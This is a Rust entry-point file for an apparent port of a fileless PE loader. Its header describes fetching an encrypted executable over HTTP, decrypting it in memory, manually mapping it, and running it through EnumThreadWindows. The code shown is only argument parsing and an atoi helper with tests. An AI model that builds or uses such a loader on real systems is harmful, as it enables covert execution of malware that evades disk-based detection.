//! Rust rewrite of FilelessPELoader (https://github.com/... original C++ PoC).
//!
//! Pipeline (identical to the original):
//!   1. Fetch AES-256-CBC ciphertext and key blob over plain HTTP (WinHTTP).
//!   2. Decrypt in memory (SHA-256 derived key, zero IV, PKCS#7).
//!   3. Manually map the decrypted PE into this process, repair its IAT
//!      (hooking cmdline/exit APIs), and invoke its entry point via
//!      EnumThreadWindows.
//!
//! Usage: rust-fileless-peloader <Host> <Port> <Cipher> <Key>

mod crypto;

#[cfg(windows)]
mod loader;

use std::process::ExitCode;

/// Windows-side implementation lives in `loader` (uses the `windows` crate).
#[cfg(not(windows))]
fn platform_main(_host: &str, _port: u16, _cipher: &str, _key: &str) -> i32 {
    eprintln!("[-] This loader only runs on Windows.");
    1
}

#[cfg(windows)]
fn platform_main(host: &str, port: u16, cipher: &str, key: &str) -> i32 {
    match loader::run(host, port, cipher, key) {
        Ok(code) => code,
        Err(err) => {
            // Original printed a message and returned a negative code here.
            eprintln!("[+] Failed: {err}");
            err.exit_code()
        }
    }
}

fn main() -> ExitCode {
    // argv[0..4]: program, host, port, cipher-resource, key-resource.
    let args: Vec<String> = std::env::args().collect();
    if args.len() != 5 {
        // Byte-for-byte compatible with the original printf format.
        let prog = args.first().map(String::as_str).unwrap_or("FilelessPELoader.exe");
        println!("[+] Usage: {prog} <Host> <Port> <Cipher> <Key>");
        return ExitCode::from(1);
    }

    let host = args[1].clone();
    // atoi semantics: parse leading integer, no error on garbage/overflow.
    let port = atoi(&args[2]) as u16;
    let cipher = args[3].clone();
    let key = args[4].clone();

    ExitCode::from(platform_main(&host, port, &cipher, &key) as u8)
}

/// Emulates C `atoi`: skip leading whitespace, optional sign, consume digits,
/// saturating on overflow, 0 when nothing parses.
pub fn atoi(s: &str) -> i32 {
    let t = s.trim_start();
    let (neg, digits) = match t.strip_prefix('-') {
        Some(rest) => (true, rest),
        None => (false, t.strip_prefix('+').unwrap_or(t)),
    };
    let mut value: i64 = 0;
    for c in digits.chars() {
        match c.to_digit(10) {
            Some(d) => {
                value = value * 10 + d as i64;
                if value > i32::MAX as i64 {
                    // atoi is UB on overflow; MSVC CRT returns INT_MAX-ish.
                    // Saturate deterministically instead.
                    return if neg { i32::MIN } else { i32::MAX };
                }
            }
            None => break,
        }
    }
    if neg { -(value as i32) } else { value as i32 }
}

#[cfg(test)]
mod tests {
    use super::atoi;

    #[test]
    fn atoi_matches_c_semantics() {
        assert_eq!(atoi("80"), 80);
        assert_eq!(atoi(" 443"), 443);
        assert_eq!(atoi("80abc"), 80);
        assert_eq!(atoi("abc"), 0);
        assert_eq!(atoi(""), 0);
        assert_eq!(atoi("-5"), -5);
        assert_eq!(atoi("+7"), 7);
        assert_eq!(atoi("99999999999"), i32::MAX);
    }
}
